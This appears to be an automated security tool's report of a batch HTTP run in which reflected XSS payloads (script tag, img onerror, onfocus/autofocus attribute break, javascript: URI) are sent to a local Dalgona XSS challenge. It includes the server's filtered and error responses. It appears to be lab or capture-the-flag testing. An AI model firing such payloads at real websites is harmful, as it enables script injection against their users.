# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-3-1
- **Identifier**: reflected_xss_basic_payload_te
- **Call ID**: 3EQrIatLYKULPPvWcx6zMi8Be9a

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32815
concurrent: 4
delay-seconds: 0
https: auto
keyword: alert
max-body-size: 8192
method: GET
paths: |-
    /page?name=<script>alert('XSS')</script>
    /page?name="><img src=x onerror=alert('XSS')>
    /page?name=' onfocus=alert('XSS') autofocus='
    /page?name=javascript:alert('XSS')
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 4
[info] Concurrency: 4, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [1/4] /page?name=<script>alert('XSS')</script> -> Status: 200, Size: 811 bytes
[info] [2/4] /page?name="><img src=x onerror=alert('XSS')> -> Status: 0, Size: 0 bytes
[info] [3/4] /page?name=' onfocus=alert('XSS') autofocus=' -> Status: 0, Size: 0 bytes
[info] [4/4] /page?name=javascript:alert('XSS') -> Status: 200, Size: 811 bytes
[info] === Batch Request Summary ===
[info] Total: 4, Success: 4, Filtered: 0, Errors: 0
[info] Request #2: Found keyword 'alert' in response
[info] Request #3: Found keyword 'alert' in response
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-4000793823.txt
[info] === Batch HTTP Request Results ===
Total Requests: 4
Successful: 4
Filtered: 0
Errors: 0

--- Request #1 ---
Path: /page?name=<script>alert('XSS')</script>
Status: 200
Size: 811 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sat, 30 May 2026 06:12:36 GMT
Content-Length: 811


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss21.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: 'script'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." >>
                </form>
            </div>
        </div>
    </html>


--- Request #2 ---
Path: /page?name="><img src=x onerror=alert('XSS')>
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ('GET /page?name="&gt;&lt;img src=x onerror=alert(\'XSS\')&gt; HTTP/1.1').
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>



Keyword Match [alert]:
   4 | <body>
   5 | <h1>Error response</h1>
   6 | <p>Error code 400.
   7 > <p>Message: Bad request syntax ('GET /page?name="&gt;&lt;img src=x onerror=alert(\'XSS\')&gt; HTTP/1.1').
                                                                                   ^~~~~~                        
   8 | <p>Error code explanation: 400 = Bad request syntax or unsupported method.
   9 | </body>
  10 | 


--- Request #3 ---
Path: /page?name=' onfocus=alert('XSS') autofocus='
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ("GET /page?name=' onfocus=alert('XSS') autofocus=' HTTP/1.1").
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>



Keyword Match [alert]:
   4 | <body>
   5 | <h1>Error response</h1>
   6 | <p>Error code 400.
   7 > <p>Message: Bad request syntax ("GET /page?name=' onfocus=alert('XSS') autofocus=' HTTP/1.1").
                                                                  ^~~~~~                              
   8 | <p>Error code explanation: 400 = Bad request syntax or unsupported method.
   9 | </body>
  10 | 


--- Request #4 ---
Path: /page?name=javascript:alert('XSS')
Status: 200
Size: 811 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sat, 30 May 2026 06:12:36 GMT
Content-Length: 811


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss21.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: 'script'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." >>
                </form>
            </div>
        </div>
    </html>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      /page?name=<script>alert('XSS')</script>           200      811       
[info] 2      /page?name="><img src=x onerror=alert('XSS')>      0        0         
[info] 3      /page?name=' onfocus=alert('XSS') autofocus='      0        0         
[info] 4      /page?name=javascript:alert('XSS')                 200      811       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
